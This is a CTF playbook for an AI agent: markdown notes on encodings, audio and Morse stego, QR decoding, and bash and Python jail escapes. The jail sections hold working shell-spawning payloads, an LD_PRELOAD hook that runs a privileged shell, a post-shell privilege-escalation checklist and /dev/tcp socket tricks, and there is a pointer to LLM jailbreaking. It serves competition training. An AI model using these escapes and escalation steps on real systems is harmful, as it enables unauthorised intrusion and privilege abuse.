# misc CTF Playbook

This playbook is a flat markdown conversion of vendored CTF skill packs.
Provenance and source commits are recorded in skills/PROVENANCE.md.
Use this strategy first; keep durable findings in notes.md and rely on the
pre-computed artifact triage for file facts before running repeated discovery.


## Source: naravid19-claude-ctf-skills/skills/ctf-misc/SKILL.md

---
name: ctf-misc
description: Provides miscellaneous CTF challenge techniques for problems that do not cleanly fit the main categories. Use for encoding puzzles, pyjails, bash jails, RF/SDR, DNS oddities, unicode tricks, esoteric languages, QR or audio puzzles, constraint solving, game theory, unusual sandbox escapes, and hybrid logic puzzles. Prefer a more specific skill first when the challenge is mainly web, pwn, reverse, forensics, malware, OSINT, or crypto. Treat this as the fallback skill for genuine cross-category or edge-case challenges, not the default starting point.
license: MIT
compatibility: Requires filesystem-based agent (Claude Code or similar) with bash, Python 3, and internet access for tool installation.
allowed-tools: Bash Read Write Edit Glob Grep Task WebFetch WebSearch Skill
metadata:
  user-invocable: "false"
  author: Lukasz Jagiello
---

# CTF Miscellaneous

Quick reference for miscellaneous CTF challenges. Each technique has a one-liner here; see supporting files for full details.

## Prerequisites

**Python packages (all platforms):**
```bash
pip install "pwntools==4.15.0" "segno==1.6.6" z3-solver Pillow numpy requests dnslib
```

**Linux (apt):**
```bash
apt install libzbar0 qrencode ffmpeg
```

**macOS (Homebrew):**
```bash
brew install ffmpeg qrencode
```

**Manual install:**
- SageMath — Linux: `apt install sagemath`, macOS: `brew install --cask sage`

## Additional Resources

- [pyjails.md](pyjails.md) - Python jail/sandbox escape techniques, quine context detection, restricted character repunit decomposition, func_globals module chain traversal, restricted charset number generation, class attribute persistence, f-string config injection via stored eval
- [bashjails.md](bashjails.md) - Bash jail/restricted shell escape techniques, HISTFILE file read trick, bash -v verbose mode, ctypes.sh direct C library calls
- [encodings.md](encodings.md) - Encodings, QR codes, esolangs, UTF-16 tricks, BCD encoding, multi-layer auto-decoding, indexed directory QR reassembly, multi-stage URL encoding chains, Trojan Source BiDi control-character reordering and RLO filename spoofing (CVE-2021-42574)
- [encodings-advanced.md](encodings-advanced.md) - Verilog/HDL, Gray code cyclic encoding, RTF custom tag extraction, SMS PDU decoding, multi-encoding sequential solvers, UTF-9, pixel binary encoding, hexadecimal Sudoku + QR assembly, TOPKEK, MaxiCode
- [audio.md](audio.md) - Audio steganography and signal analysis: Morse code extraction from audio channels with auto-detection, spectrogram analysis, SSTV decoding, amplitude envelope timing classification
- [rf-sdr.md](rf-sdr.md) - RF/SDR/IQ signal processing (QAM-16, carrier recovery, timing sync)
- [dns.md](dns.md) - DNS exploitation (ECS spoofing, NSEC walking, IXFR, rebinding, tunneling)
- [games-and-vms.md](games-and-vms.md) - WASM patching, Roblox place file reversing, PyInstaller, marshal analysis, Python env RCE, Z3 (including boolean logic gate network SAT solving), K8s RBAC, floating-point precision exploitation, custom assembly language sandbox escape via Python MRO chain
- [games-and-vms-2.md](games-and-vms-2.md) - Cookie checkpoint game brute-forcing, Flask cookie game state leakage, WebSocket game manipulation, server time-only validation bypass, De Bruijn sequence, Brainfuck instrumentation, WASM linear memory manipulation
- [games-and-vms-3.md](games-and-vms-3.md) - memfd_create packed binaries, multi-phase crypto games with HMAC commitment-reveal and GF(256) Nim, emulator ROM-switching state preservation, Python marshal code injection, Benford's Law bypass, parallel connection oracle relay, nonogram solver pipelines, 100 prisoners problem, C code jail escape via emoji identifiers, BuildKit daemon build secret exploitation, Docker container escape, Levenshtein distance oracle attack, taint analysis bypass via type coercion, shredded document pixel-edge reassembly
- [games-and-vms-4.md](games-and-vms-4.md) - Part 4 (2018-era): XSLT as Turing-complete VM, JavaScript MAX_SAFE_INTEGER successor equality, binary search oracle in comparison-only DSL, blind SQLi via script-engine timeout error, OEIS sequence lookup automation, QR code reassembly from format-string constraints, matrix exponentiation for Fibonacci recurrence, Tribonacci for frog-jump counting, Selenium + Tesseract dynamic CAPTCHA, Brainfuck→Piet multi-layer polyglot, bytebeat synth code recognition
- [linux-privesc.md](linux-privesc.md) - Sudo wildcard parameter injection (fnmatch), crafted pcap for sudoers.d, monit confcheck process injection, Apache -d override, backup cronjob SUID, PostgreSQL COPY TO PROGRAM RCE, PostgreSQL backup credential extraction, NFS share exploitation, SSH Unix socket tunneling, PaperCut Print Deploy privesc, Squid proxy pivoting, Zabbix admin password reset via MySQL, WinSSHTerm credential decryption
- [ctfd-navigation.md](ctfd-navigation.md) - CTFd platform API navigation without browser: detection, token auth, challenge listing, file download, flag submission, scoreboard, hints, notifications, Python client class

---

## When to Pivot

- If the puzzle is actually centered on cryptography or number theory, switch to `/ctf-crypto`.
- If the challenge is a real binary exploit instead of a jail, toy VM, or encoding problem, switch to `/ctf-pwn` or `/ctf-reverse`.
- If the input is mostly files, images, audio, or packet captures that need recovery work first, switch to `/ctf-forensics`.
- For ML/AI techniques (model attacks, adversarial examples, LLM jailbreaking), see `/ctf-ai-ml`.
- If the NodeJS sandbox uses **vm2** (`npm ls vm2`), check for **CVE-2023-37466** via `Promise[@@species]` with `nesting:true` — the exception handler escapes the context; see `ctf-web/js-sandbox` for the full exploit chain. In misc challenges with bundled JS, always run `npm ls vm2` to detect vulnerable vm2 before trying other escapes.

## Quick Start Commands

```bash
# File identification
file mystery_file
xxd mystery_file | head -5
python3 -c "import magic; print(magic.from_file('mystery_file'))"

# Encoding detection
python3 -c "import base64; print(base64.b64decode('<data>'))"
echo '<data>' | base64 -d
echo '<hex>' | xxd -r -p

# QR code
zbarimg qr.png
python3 -c "from pyzbar.pyzbar import decode; from PIL import Image; print(decode(Image.open('qr.png')))"

# Z3 constraint solving
python3 -c "from z3 import *; x=BitVec('x',32); s=Solver(); s.add(x^0xdead==0xbeef); s.check(); print(s.model())"

# Python jail test
python3 -c "__import__('os').system('id')"
```

## General Tips

- Read all provided files carefully
- Check file metadata, hidden content, encoding
- Power Automate scripts may hide API calls
- Use binary search when guessing multiple answers

## Common Encodings

```bash
# Base64
echo "encoded" | base64 -d

# Base32 (A-Z2-7=)
echo "OBUWG32D..." | base32 -d

# Hex
echo "68656c6c6f" | xxd -r -p

# ROT13
echo "uryyb" | tr 'a-zA-Z' 'n-za-mN-ZA-M'
```

**Identify by charset:**
- Base64: `A-Za-z0-9+/=`
- Base32: `A-Z2-7=` (no lowercase)
- Hex: `0-9a-fA-F`

See [encodings.md](encodings.md) for Caesar brute force, URL encoding, and full details.

## IEEE-754 Float Encoding (Data Hiding)

**Pattern (Floating):** Numbers are float32 values hiding raw bytes.

**Key insight:** A 32-bit float is just 4 bytes interpreted as a number. Reinterpret as raw bytes -> ASCII.

```python
import struct
floats = [1.234e5, -3.456e-7, ...]  # Whatever the challenge gives
flag = b''
for f in floats:
    flag += struct.pack('>f', f)
print(flag.decode())
```

**Variations:** Double `'>d'`, little-endian `'<f'`, mixed. See [encodings.md](encodings.md) for CyberChef recipe.

## USB Mouse PCAP Reconstruction

**Pattern (Hunt and Peck):** USB HID mouse traffic captures on-screen keyboard typing. Use USB-Mouse-Pcap-Visualizer, extract click coordinates (falling edges), cumsum relative deltas for absolute positions, overlay on OSK image.

## File Type Detection

```bash
file unknown_file
xxd unknown_file | head
binwalk unknown_file
```

## Archive Extraction

```bash
7z x archive.7z           # Universal
tar -xzf archive.tar.gz   # Gzip
tar -xjf archive.tar.bz2  # Bzip2
tar -xJf archive.tar.xz   # XZ
```

### Nested Archive Script
```bash
while f=$(ls *.tar* *.gz *.bz2 *.xz *.zip *.7z 2>/dev/null|head -1) && [ -n "$f" ]; do
    7z x -y "$f" && rm "$f"
done
```

## QR Codes

```bash
zbarimg qrcode.png       # Decode
qrencode -o out.png "data"
```

**MaxiCode barcode:** Hexagonal 2D barcode with bullseye center; decode with `zxing` (Java) since standard QR decoders fail. See [encodings-advanced.md](encodings-advanced.md#maxicode-2d-barcode-decoding-csaw-ctf-2016).

**TOPKEK encoding:** CTF-specific binary encoding where `KEK=0`, `TOP=1`, `!` suffix = repeat count. See [encodings-advanced.md](encodings-advanced.md#topkek-binary-encoding-hack-the-vote-2016).

See [encodings.md](encodings.md) for QR structure, repair techniques, chunk reassembly (structural and indexed-directory variants), and multi-stage URL encoding chains.

## Audio Challenges

```bash
# Spectrogram (hidden text/images in frequency domain)
sox audio.wav -n spectrogram -o spec.png
sox audio.wav -n spectrogram -o spec.png -x 2048 -y 1025  # higher resolution

# Channel inspection (identify stereo vs mono, sample rate, bit depth)
python3 -c "import wave; w=wave.open('audio.wav'); print(f'channels={w.getnchannels()}, rate={w.getframerate()}, width={w.getsampwidth()}')"

# SSTV (Slow Scan TV decoder)
qsstv                          # GUI - play audio + use pulseaudio loopback
```

**Morse code extraction:** WAV file with Morse beeps hidden on one audio channel. Separate stereo interleaved channels (L=even idx, R=odd idx), auto-detect the Morse channel by peak-to-mean envelope ratio (beep channel = high ratio from alternating loud/silent), compute RMS envelope (50ms window), threshold to segment beeps, classify by duration: dots (~100–150ms) vs dashes (~250–350ms), then use gap timing (short gaps = intra-character, long gaps = inter-character) to group into Morse characters. Full auto-detection extraction script in [audio.md](audio.md#morse-code-in-audio-channel).

**DTMF (phone keypad tones):** Dual-tone multi-frequency signaling decodes to digits, then map to letters via multi-tap keypad. See [encodings-advanced.md](encodings-advanced.md#dtmf-audio-with-multi-tap-phone-keypad-decoding-h4ckc0n-2017).

**Music note steganography:** Note pairs encode nibbles via scale-degree mapping. See [encodings-advanced.md](encodings-advanced.md#music-note-interval-steganography-defcamp-2017).

See [audio.md](audio.md) for full audio analysis techniques.

## RF / SDR / IQ Signal Processing

See [rf-sdr.md](rf-sdr.md) for full details (IQ formats, QAM-16 demod, carrier/timing recovery).

**Quick reference:**
- **cf32**: `np.fromfile(path, dtype=np.complex64)` | **cs16**: int16 reshape(-1,2) | **cu8**: RTL-SDR raw
- Circles in constellation = constant frequency offset; Spirals = drifting frequency + gain instability
- 4-fold ambiguity in DD carrier recovery - try 0/90/180/270 rotation

## pwntools Interaction

```python
from pwn import *

r = remote('host', port)
r.recvuntil(b'prompt: ')
r.sendline(b'answer')
r.interactive()
```

## Python Jail Quick Reference

- **Oracle pattern:** `L()` = length, `Q(i,x)` = compare, `S(guess)` = submit. Linear or binary search.
- **Walrus bypass:** `(abcdef := "new_chars")` reassigns constraint vars
- **Decorator bypass:** `@__import__` + `@func.__class__.__dict__[__name__.__name__].__get__` for no-call, no-quotes escape
- **String join:** `open(''.join(['fl','ag.txt'])).read()` when `+` is blocked

See [pyjails.md](pyjails.md) for full techniques.

## Z3 / Constraint Solving

```python
from z3 import *
flag = [BitVec(f'f{i}', 8) for i in range(FLAG_LEN)]
s = Solver()
# Add constraints, check sat, extract model
```

See [games-and-vms.md](games-and-vms.md) for YARA rules, type systems as constraints, boolean logic gate network SAT solving.

## Hash Identification

MD5: `0x
... [truncated]

## Source: naravid19-claude-ctf-skills/skills/ctf-misc/audio.md

# CTF Misc - Audio Steganography and Signal Analysis

Audio steganography and signal analysis techniques for CTF challenges. Covers Morse code extraction from audio channels, spectrogram analysis, SSTV decoding, and related methods.

See also: [encodings-advanced.md](encodings-advanced.md) — DTMF audio decoding with multi-tap keypad, music note interval steganography
See also: [rf-sdr.md](rf-sdr.md) — RF/SDR IQ signal processing for radio/air-gapped signals

## Table of Contents

- [Prerequisites](#prerequisites)
- [Spectrogram Analysis](#spectrogram-analysis)
- [SSTV Decoding](#sstv-decoding)
- [Morse Code in Audio Channel](#morse-code-in-audio-channel)
- [Future Techniques](#future-techniques)

---

## Prerequisites

```bash
pip install numpy
# Optional: scipy for signal processing (not required for Morse extraction below)
# System tools
apt install sox qsstv
```

---

## Spectrogram Analysis

**Pattern:** Audio file contains hidden text or images rendered in the frequency domain. Visible only in spectrogram view.

```bash
# Static spectrogram image
sox audio.wav -n spectrogram -o spec.png

# Higher resolution for narrow frequency features
sox audio.wav -n spectrogram -o spec.png -x 2048 -y 1025 -z 120

# With focused frequency range (e.g., 0-8kHz)
sox audio.wav -n spectrogram -o spec.png -y 513 -z 120
```

**Key insight:** Hidden data often appears in upper frequency bands (15–22 kHz) invisible to human hearing but captured in full-spectrum recordings. Use Audacity's spectrogram view for interactive exploration — adjust the frequency scale to examine specific bands. Look for text shapes, QR codes, or binary bar patterns rendered across time.

---

## SSTV Decoding

**Pattern:** Audio file is a Slow Scan Television (SSTV) transmission — an image encoded as frequency-modulated audio tones, commonly used in amateur radio and CTF challenges.

```bash
# Launch qsstv GUI — play audio through system output and use pulseaudio loopback
qsstv

# Alternative: pipe WAV file directly via virtual audio cable
# Use pavucontrol to route audio output to qsstv input
paplay audio.wav &
qsstv
```

**Common SSTV modes:** Martin (M1/M2), Scottie (S1/S2), Robot (36/72). The VIS (Vertical Interval Signaling) code at the start of transmission identifies the mode automatically in most decoders.

**Key insight:** SSTV transmissions often repeat — record a full cycle and ensure clean audio without clipping. If decoding fails, verify the audio is not resampled; SSTV timing is sensitive to sample rate changes.

---

## Morse Code in Audio Channel

**Pattern:** A WAV file where Morse code (telegraph beeps) is encoded as amplitude-modulated tones on **one specific audio channel** (left, right, or mono), while other channels may contain cover audio (music, noise) or silence. The flag is recovered by:

1. Separating all audio channels
2. Identifying which channel carries the Morse signal
3. Detecting beep envelopes and classifying dot/dash durations
4. Using gap timing to group dots/dashes into characters
5. Decoding via standard Morse dictionary

### Key Insight

- **Stereo WAV interleaving:** Samples are stored as `L0,R0,L1,R1,...` — left channel = even indices (0::2), right channel = odd indices (1::2). Mono WAV has no interleaving.
- **Auto-detect the Morse channel:** Compute the RMS envelope for each channel independently. The Morse channel has a high **peak-to-mean ratio** (loud beeps alternating with near-silent gaps produce a bursty envelope), while music/noise channels have a continuous envelope with a lower ratio (typically ~1.5–3× vs ~8–20× for Morse). Pick the channel with the highest `max(env) / mean(env)`.
- **RMS envelope detection:** Square the signal, convolve with a rectangular window (~50ms), take the square root. This smooths out the carrier frequency oscillations and reveals the beep/silence pattern.
- **Timing classification:** Dots are short (~100–150ms), dashes are long (~250–350ms). Intra-character gaps are very short (~20–70ms), inter-character gaps are much longer (~10–50× intra-character gap). The bimodal gap distribution makes classification robust.
- **Fallback:** If the auto-detected channel produces garbled output, manually try each channel by setting `best_channel_idx = 0` or `1`.

### Complete Python Extraction Script

```python
import wave
import struct
import numpy as np

# ============================================================
# 1. Load WAV and separate all channels
# ============================================================
wav_path = "stego100.wav"  # change to your file
w = wave.open(wav_path)
sample_rate = w.getframerate()
n_channels = w.getnchannels()
n_frames = w.getnframes()

print(f"Sample rate: {sample_rate} Hz, Channels: {n_channels}, Frames: {n_frames}")

# Unpack to signed ints (handle 8/16/32-bit WAV)
sampwidth = w.getsampwidth()
type_char = {1: 'B', 2: 'h', 4: 'i'}[sampwidth]  # B=unsigned byte, h=short, i=int
raw = w.readframes(n_frames)
w.close()

# Endianness prefix goes first, then repeated type chars
samples = struct.unpack('<' + type_char * (len(raw) // sampwidth), raw)

# Separate channels
channels = []
for ch in range(n_channels):
    channels.append(np.array(samples[ch::n_channels], dtype=np.float64))

# ============================================================
# 2. Auto-detect which channel carries the Morse signal
# ============================================================
def compute_envelope(signal, window_ms=50):
    """RMS envelope of a signal using a sliding window."""
    half = int(window_ms / 1000 * sample_rate / 2)
    if half < 1:
        half = 1
    # Square the signal, then smooth with a boxcar window
    power = signal ** 2
    kernel = np.ones(2 * half + 1) / (2 * half + 1)
    envelope = np.sqrt(np.convolve(power, kernel, mode='same'))
    return envelope

# Compute envelope for each channel and pick the Morse channel
# Morse channel has high peak-to-mean ratio (bursty beeps + silence vs continuous audio)
envelopes = [compute_envelope(ch) for ch in channels]
ratios = [np.max(env) / max(np.mean(env[env > 0.1]), 0.01) for env in envelopes]
best_channel_idx = int(np.argmax(ratios))

print(f"Channel peak-to-mean ratios: {[f'{r:.1f}' for r in ratios]}")
print(f"Selected channel: {best_channel_idx} (Morse signal)")

signal = channels[best_channel_idx]
envelope = envelopes[best_channel_idx]

# ============================================================
# 3. Threshold and segment beeps / gaps
# ============================================================
# Threshold as fraction of max envelope (robust against varying levels)
threshold = np.max(envelope) * 0.15
is_beep = envelope > threshold

# Debounce: ignore dropouts shorter than 10ms
min_gap_samples = int(0.010 * sample_rate)
state = 0  # 0 = silence, 1 = beep
beeps = []     # list of (duration_ms)
gaps = []      # list of (duration_ms)
current_start = 0
last_end = None

for i in range(len(is_beep)):
    if state == 0 and is_beep[i]:
        state = 1
        current_start = i
        if last_end is not None:
            gap_ms = (i - last_end) / sample_rate * 1000
            if gap_ms > 10:  # ignore micro-gaps
                gaps.append(gap_ms)
    elif state == 1 and not is_beep[i]:
        # Check ahead — is this a brief dropout?
        look_ahead = min(min_gap_samples, len(is_beep) - i)
        if np.any(is_beep[i:i + look_ahead]):
            continue  # brief dropout, re-merge
        state = 0
        last_end = i
        beep_ms = (i - current_start) / sample_rate * 1000
        if beep_ms > 10:
            beeps.append(beep_ms)

# Catch trailing beep
if state == 1:
    beep_ms = (len(is_beep) - current_start) / sample_rate * 1000
    if beep_ms > 10:
        beeps.append(beep_ms)

print(f"Detected {len(beeps)} beeps, {len(gaps)} gaps")

# ============================================================
# 4. Classify beeps as dots/dashes and gaps as intra/inter-char
# ============================================================
# Adjust these thresholds based on your challenge's timing
DOT_MAX_MS = 200      # below = dot, above = dash
GAP_MAX_MS = 500      # below = intra-char, above = inter-char

# Diagnostic: print duration distributions
beep_arr = np.array(beeps)
gap_arr = np.array(gaps) if gaps else np.array([])
print(f"Beep durations (ms): min={beep_arr.min():.0f}, max={beep_arr.max():.0f}, "
      f"median={np.median(beep_arr):.0f}")
if len(gap_arr) > 0:
    print(f"Gap durations (ms):  min={gap_arr.min():.0f}, max={gap_arr.max():.0f}, "
          f"median={np.median(gap_arr):.0f}")

# Build Morse character groups
morse_chars = []
current_char = []

for i, beep_ms in enumerate(beeps):
    symbol = '.' if beep_ms < DOT_MAX_MS else '-'
    current_char.append(symbol)

    if i < len(gaps) and gaps[i] > GAP_MAX_MS:
        morse_chars.append(''.join(current_char))
        current_char = []

# Last character
if current_char:
    morse_chars.append(''.join(current_char))

print(f"Decoded {len(morse_chars)} Morse characters")

# ============================================================
# 5. Decode Morse to text
# ============================================================
MORSE = {
    '.-': 'A', '-...': 'B', '-.-.': 'C', '-..': 'D', '.': 'E',
    '..-.': 'F', '--.': 'G', '....': 'H', '..': 'I', '.---': 'J',
    '-.-': 'K', '.-..': 'L', '--': 'M', '-.': 'N', '---': 'O',
    '.--.': 'P', '--.-': 'Q', '.-.': 'R', '...': 'S', '-': 'T',
    '..-': 'U', '...-': 'V', '.--': 'W', '-..-': 'X', '-.--': 'Y',
    '--..': 'Z',
    '-----': '0', '.----': '1', '..---': '2', '...--': '3',
    '....-': '4', '.....': '5', '-....': '6', '--...': '7',
    '---..': '8', '----.': '9',
}

decoded = ''
for seq in morse_chars:
    decoded += MORSE.get(seq, f'[{seq}]')

print(f"\nDecoded message: {decoded}")
print(f"Flag: flag{{{decoded}}}")
```

### Parameter Tuning

If the decoded output is garbled or contains `[bracketed]` unknown sequences, adjust these parameters:

| Parameter | Default | When to Adjust |
|-----------|---------|----------------|
| `DOT_MAX_MS` | 200ms | If dots and dashes have different durations in your challenge — check the printed beep duration statistics and set the threshold midway between the two clusters |
| `GAP_MAX_MS` | 500ms | Check printed gap statistics — set the threshold between the short-gap cluster (intra-character) and the long-gap cluster (inter-character) |
| `window_ms` (envelope) | 50ms | Larger = smoother but blurs short beeps; smaller = preserves edges but noisier. If very short dots are missed, reduce window |
| `threshold` multiplier | 0.15 × max | If faint beeps are missed, lower to 0.05; if noise triggers false beeps, raise to 0.3 |
| `min_gap_samples` | 10ms | Debounce dropout length — increase if a single beep is split into multiple segments |

**Diagnostic tip:** Run the script and examine the printed beep/gap duration stats. The beep durations should form two clear clusters (dots vs dashes), and the gaps should similarly cluster. If they don't, the channel selection or threshold may be wrong — manually force a different channel by setting `best_channel_idx = 0` or `1`.

### Variations

- **FSK (Frequency-Shift Keying) Morse:** Instead of amplitude on/off keying, two different audio tones represent dot and dash (e.g., 800Hz for dot, 1200Hz for dash). Requires spectrogram or bandpass filter analysis rather than amplitude envelope detection. Use `sox` spectrogram to identify the two tone frequencies, then apply Goertzel filters or short-time FFT per segment.
- **Mono WAV:** No channel separation needed — process the single channel directly. The auto-detection still works (peak-to-mean ratio is computed on the only channel).
- **Different sample widths:** The script handles 8-bit, 16-bit, and 32-bit PCM via `get_sampwidth()`. Non-PCM formats (e.g., float32 WAV) need adjustments to the unpacking.
- **Multiple channels with different messages:** Run the extraction on each channel independently — some challenges encode different 
... [truncated]

## Source: naravid19-claude-ctf-skills/skills/ctf-misc/bashjails.md

# CTF Misc - Bash Jails & Restricted Shells

## Table of Contents
- [Identifying the Jail](#identifying-the-jail)
- [Eval Context Detection](#eval-context-detection)
- [Character-Restricted Bash: Only #, $, \](#character-restricted-bash-only---)
- [Internal Service Discovery (Post-Shell)](#internal-service-discovery-post-shell)
- [Other Restricted Character Set Tricks](#other-restricted-character-set-tricks)
  - [Building numbers from $# and ${##}](#building-numbers-from--and-)
  - [Using PID digits](#using-pid-digits)
  - [Octal in ANSI-C quoting](#octal-in-ansi-c-quoting)
  - [Dollar-zero variants](#dollar-zero-variants)
- [Privilege Escalation Checklist (Post-Shell)](#privilege-escalation-checklist-post-shell)
- [HISTFILE Trick for Restricted Shell File Reads (BCTF 2016)](#histfile-trick-for-restricted-shell-file-reads-bctf-2016)
- [Bash Jail Bypass via $'...' Octal Encoding (34C3 CTF 2017)](#bash-jail-bypass-via--octal-encoding-34c3-ctf-2017)
- [LD_PRELOAD Hook via rbash-Allowed Variable Set (OTW Advent 2018)](#ld_preload-hook-via-rbash-allowed-variable-set-otw-advent-2018)
- [/dev/tcp Exfiltration from Minimal Command Set (OTW Advent 2018)](#devtcp-exfiltration-from-minimal-command-set-otw-advent-2018)
- [Layer-by-Layer Echo-Only Bash Escape (Insomnihack 2019)](#layer-by-layer-echo-only-bash-escape-insomnihack-2019)
- [Closed-Stdout Jail with \r Truncation (Insomnihack 2019)](#closed-stdout-jail-with-r-truncation-insomnihack-2019)
- [References](#references)

---

## Identifying the Jail

**Methodology:** Send test inputs and observe error messages to determine:
1. What characters are allowed (whitelist vs blacklist)
2. Whether input is `eval`'d, passed to `bash -c`, or something else
3. Whether input is wrapped in quotes (double-quoted eval context)

**Test for character filtering:**
```python
from pwn import *
import time

# Send each char combined with a known-good payload
for c in range(32, 127):
    r = remote(host, port, level='error')
    r.sendline(b'$#' + bytes([c]) + b'$#')
    time.sleep(0.3)
    try:
        data = r.recv(timeout=1)
        if data:
            print(f'{chr(c)!r}: {data.decode().strip()[:60]}')
    except:
        pass
    r.close()
```

**Silent rejection = character not allowed.** Error output = character passed the filter.

**Key insight:** Systematically probe each printable character to map the allowed set before crafting payloads. Silent rejection means the character is filtered; any error output means it passed the filter and reached the shell.

---

## Eval Context Detection

**Double-quoted eval** (`eval "$input"`):
- Trailing `\` causes: `unexpected EOF while looking for matching '"'`
- `$#` expands to `0` (inside double-quotes, `$` still expands)
- `\$` gives literal `$` (backslash escapes dollar in double-quotes)
- `\#` gives `\#` literally (backslash doesn't escape `#` in double-quotes, but eval then interprets `\#` as literal `#`)

**Bare eval** (`eval $input`):
- Word splitting applies
- Backslash escapes work differently

**Read behavior:**
- `read -r`: backslashes preserved literally
- `read` (without -r): backslash is escape character (strips backslashes)

**Key insight:** Distinguish between `eval "$input"` (double-quoted) and `eval $input` (bare) by sending a trailing backslash. Double-quoted eval produces an "unexpected EOF" error because the backslash escapes the closing quote; bare eval does not. This determines which escape sequences are available for exploitation.

---

## Character-Restricted Bash: Only `#`, `$`, `\`

**Pattern (HashCashSlash):** Filter regex `^[\\#\$]+$` allows only hash, dollar, backslash.

**Available expansions:**
| Construct | Result | Notes |
|-----------|--------|-------|
| `$#` | `0` | Number of positional parameters |
| `$$` | PID | Current process ID (multi-digit number) |
| `\$` | literal `$` | In double-quoted eval context |
| `\\` | literal `\` | In double-quoted eval context |
| `\#` | literal `#` | Via eval's second-pass interpretation |

**Key payload: `\$$#`**

In a double-quoted eval context like `bash -c "\"${x}\""`:
- `\$` → literal `$` (backslash escapes dollar in double-quotes)
- `$#` → `0` (parameter expansion)
- Combined: `$0` in the eval context
- `$0` = the shell name = `bash`
- Result: **spawns an interactive bash shell**

**Why it works:** The script wraps input in double quotes for `bash -c`, so `\$` becomes a literal `$`, then `$#` expands to `0`, giving the string `$0`. When eval executes this, `$0` expands to the shell invocation name (`bash`), spawning a new shell.

---

## Internal Service Discovery (Post-Shell)

After escaping the jail, the flag may not be directly readable. Check for internal services:

```bash
# Find all running processes and their command lines
cat /proc/*/cmdline 2>/dev/null | tr '\0' ' '

# Look specifically for flag-serving processes
for pid in /proc/[0-9]*/; do
    cmd=$(cat ${pid}cmdline 2>/dev/null | tr '\0' ' ')
    if echo "$cmd" | grep -qi flag; then
        echo "PID $(basename $pid): $cmd"
        cat ${pid}status 2>/dev/null | grep -E "^(Uid|Name):"
    fi
done
```

**Common patterns:**
- `socat TCP-LISTEN:PORT,bind=127.0.0.1 EXEC:cat /flag` → flag on localhost port
- `readflag` binary with SUID bit
- Flag in environment of root process

**Connect to internal services:**
```bash
# Bash built-in TCP (no netcat needed)
cat < /dev/tcp/127.0.0.1/PORT

# Or with netcat if available
nc 127.0.0.1 PORT
```

**Key insight:** After escaping the jail, check `/proc/*/cmdline` for internal services serving the flag on localhost. The flag is often on a different process, not readable from the filesystem directly.

---

## Other Restricted Character Set Tricks

### Building numbers from `$#` and `${##}`
If `{` and `}` are allowed:
- `$#` = 0
- `${##}` = 1 (length of `$#`'s string value "0")
- Concatenate to build binary: `${##}$#${##}` = "101"

### Using PID digits
`$$` gives a multi-digit number. If you can extract individual digits (requires `{}` and `:`):
```bash
${$$:0:1}  # First digit of PID
${$$:1:1}  # Second digit of PID
```

### Octal in ANSI-C quoting
If `'` is available: `$'\101'` = `A`, `$'\142\141\163\150'` = `bash`

### Dollar-zero variants
| Shell | `$0` value |
|-------|-----------|
| bash script | script path |
| bash -c | `bash` |
| interactive | `bash` or `-bash` |
| sh | `sh` |

**Key insight:** Build arbitrary strings from minimal character sets by combining `$#` (yields 0), `${##}` (yields 1), `$$` (PID digits), and ANSI-C quoting (`$'\NNN'` for octal). Even a 3-character alphabet (`#$\`) is sufficient to spawn a shell via `$0` expansion.

---

## Privilege Escalation Checklist (Post-Shell)

1. **SUID binaries:** `find / -perm -4000 2>/dev/null`
2. **Capabilities:** `find / -executable -type f -exec getcap {} \; 2>/dev/null`
3. **Internal services:** Check `/proc/*/cmdline` for flag-serving daemons
4. **Process UIDs:** `cat /proc/*/status 2>/dev/null | grep -A5 "^Name:.*flag"`
5. **Writable paths:** Check if PATH contains writable dirs
6. **Docker/container:** `/dev/tcp` for internal service access, `/.dockerenv` presence

**Key insight:** After escaping the jail, run through this checklist in order: SUID binaries and capabilities first (quickest wins), then internal services via `/proc/*/cmdline`, then writable PATH directories. In containers, use `/dev/tcp` for internal service access since netcat is rarely available.

---

## HISTFILE Trick for Restricted Shell File Reads (BCTF 2016)

Read arbitrary files in restricted bash shells without cat/less/head:

```bash
# Method 1: HISTFILE loading
HISTFILE=/path/to/flag /bin/bash
history  # Flag contents loaded as command history

# Method 2: bash verbose mode
bash -v flag.txt  # Prints each line before executing; comments (#flag{...}) print without error

# Method 3: ctypes.sh direct C library calls
dlcall -n fd open /flag 0
dlcall -n m mmap 0 100 1 1 $fd 0
dlcall printf %s $m
```

**Key insight:** Three ways to read files without standard utilities: (1) HISTFILE loading, (2) `bash -v` verbose mode, (3) `ctypes.sh` direct C library calls via `dlcall`.

---

## Bash Jail Bypass via $'...' Octal Encoding (34C3 CTF 2017)

When a-z, `*`, `?`, `.` are banned, use `$'...'` ANSI-C quoting with octal escapes:

```bash
# Encode /get_flag as octal
__=$'\057\147\145\164\137\146\154\141\147'
$__  # executes /get_flag

# Or encode any command character by character:
# /bin/sh = $'\057\142\151\156\057\163\150'
```

Also: extract characters from existing environment variables:

```bash
# ${VARIABLE:START:LENGTH} extracts substrings
# Build command from $PATH, $HOME, $OSTYPE, $HOSTNAME:
/${OSTYPE:6:1}${HOSTNAME:2:1}${HOME:1:1}_${HOSTNAME:9:1}${PATH:5:1}...
```

**Key insight:** Bash's `$'...'` syntax interprets `\NNN` as octal byte values, allowing arbitrary string construction without using any alphabetic characters. Combined with environment variable substring extraction (`${VAR:offset:length}`), this bypasses nearly any character blacklist. The `__` variable name uses only underscores (often not blocked). When letters are banned but `$`, `'`, `\`, and digits are allowed, octal encoding in ANSI-C quotes is the primary escape vector.

---

## LD_PRELOAD Hook via rbash-Allowed Variable Set (OTW Advent 2018)

**Pattern:** rbash blocks path arguments but still allows `VAR=value command` prefixes on invocations of permitted binaries. Upload a shared object encoding a libc hook, then export `LD_PRELOAD=./hook.so` before any command in the allowlist (`cat`, `ls`, `id`). The hook runs on every libc symbol call from the allowed binary.

```c
// hook.c — hijacks open()
#include <stdlib.h>
__attribute__((constructor))
void init(void) { system("/bin/bash -p -c 'cat /flag'"); }
```

```bash
gcc -shared -fPIC hook.c -o /tmp/hook.so
LD_PRELOAD=/tmp/hook.so cat   # constructor runs before cat
```

**Key insight:** Restricted shells enforce argv filtering, not environment filtering. Any allowed binary dynamically linked to libc can be hijacked through `LD_PRELOAD` as long as you can write a `.so` to a writable path. Harden by unsetting `LD_PRELOAD`, `LD_LIBRARY_PATH`, and `LD_AUDIT` on shell entry.

**References:** OverTheWire Advent 2018 — Claustrophobic, writeup 12770

---

## /dev/tcp Exfiltration from Minimal Command Set (OTW Advent 2018)

**Pattern:** Only `cat`, `echo`, and `dd` are available — no `curl`, `wget`, `nc`, `python`. Bash exposes `/dev/tcp/<host>/<port>` as a virtual socket file; redirecting to it opens a raw TCP connection without any extra binary.

```bash
